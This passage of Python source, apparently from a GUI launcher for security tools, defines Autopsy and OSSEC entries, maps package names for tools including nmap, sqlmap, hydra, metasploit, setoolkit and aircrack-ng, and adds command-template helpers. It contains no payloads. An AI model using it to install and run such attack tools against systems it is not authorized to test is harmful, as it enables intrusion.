    ], install="Kali: sudo apt install autopsy · https://www.autopsy.com/download/",
       website="https://www.autopsy.com", notes="Forensics / incident response."),

    Tool("ossec", "OSSEC HIDS", "ossec-control", "Host-based intrusion detection "
         "(log analysis, integrity checking, rootkit detection).", C_FOR, [], [
        A("Status", "Show which OSSEC processes are running.",
          ["ossec-control", "status"]),
        A("Start", "Start the OSSEC HIDS services.",
          ["ossec-control", "start"]),
        A("Stop", "Stop the OSSEC HIDS services.",
          ["ossec-control", "stop"]),
    ], install="https://www.ossec.net/download-ossec/ (installs to /var/ossec; "
       "ossec-control is in /var/ossec/bin).", website="https://www.ossec.net",
       binaries=["ossec-control", "/var/ossec/bin/ossec-control"],
       notes="Binary usually lives at /var/ossec/bin/ossec-control."),
]


# --------------------------------------------------------------------------- #
#  Package-manager names (the "download list"). Keys: apt / pacman / brew /
#  winget / pip / pipx. The GUI picks the right one for the running OS and
#  offers a one-click install. Tools with no entry are commercial/manual.
# --------------------------------------------------------------------------- #
PKGS: dict[str, dict] = {
    "nmap": {"apt": "nmap", "pacman": "nmap", "brew": "nmap", "winget": "Insecure.Nmap"},
    "amass": {"apt": "amass", "pacman": "amass", "brew": "amass"},
    "shodan": {"pip": "shodan"},
    "maltego": {"apt": "maltego"},
    "sqlmap": {"apt": "sqlmap", "pacman": "sqlmap", "brew": "sqlmap", "pip": "sqlmap"},
    "nikto": {"apt": "nikto", "brew": "nikto"},
    "ffuf": {"apt": "ffuf", "pacman": "ffuf", "brew": "ffuf"},
    "nuclei": {"apt": "nuclei", "brew": "nuclei"},
    "burpsuite": {"apt": "burpsuite", "winget": "PortSwigger.BurpSuite.Community"},
    "zaproxy": {"apt": "zaproxy", "brew": "zap"},
    "tcpdump": {"apt": "tcpdump", "pacman": "tcpdump", "brew": "tcpdump"},
    "snort": {"apt": "snort", "brew": "snort"},
    "bettercap": {"apt": "bettercap", "pacman": "bettercap", "brew": "bettercap"},
    "openvas": {"apt": "gvm"},
    "hashcat": {"apt": "hashcat", "pacman": "hashcat", "brew": "hashcat",
                "winget": "hashcat.hashcat"},
    "john": {"apt": "john", "pacman": "john", "brew": "john"},
    "hydra": {"apt": "hydra", "pacman": "hydra", "brew": "hydra"},
    "crackmapexec": {"apt": "crackmapexec", "pipx": "netexec"},
    "metasploit": {"apt": "metasploit-framework", "brew": "metasploit"},
    "impacket": {"apt": "python3-impacket", "pip": "impacket"},
    "bloodhound": {"pipx": "bloodhound"},
    "setoolkit": {"apt": "set"},
    "aircrack": {"apt": "aircrack-ng", "pacman": "aircrack-ng", "brew": "aircrack-ng"},
    "kismet": {"apt": "kismet", "brew": "kismet"},
    "autopsy": {"apt": "autopsy"},
    # mimikatz & cobaltstrike: manual / commercial — no package entry.
}
for _t in TOOLS:
    _t.pkg = PKGS.get(_t.id, {})
    # Every tool gets an optional "Extra flags" field so power users can append
    # any flags for maximum control.
    if "extra" not in _t.fields:
        _t.fields.append("extra")


def tools_by_category() -> dict:
    out: dict[str, list] = {cat: [] for cat in CATEGORIES}
    for t in TOOLS:
        out.setdefault(t.category, []).append(t)
    return out


def template_to_str(template: list) -> str:
    """Render a command template to a display string, keeping {field} placeholders
    (and showing optional groups inline). For the terminal cheat sheet."""
    parts: list[str] = []
    for item in template:
        if isinstance(item, (list, tuple)):
            parts.append(" ".join(str(p) for p in item))
        else:
            parts.append(str(item))
    return " ".join(parts)
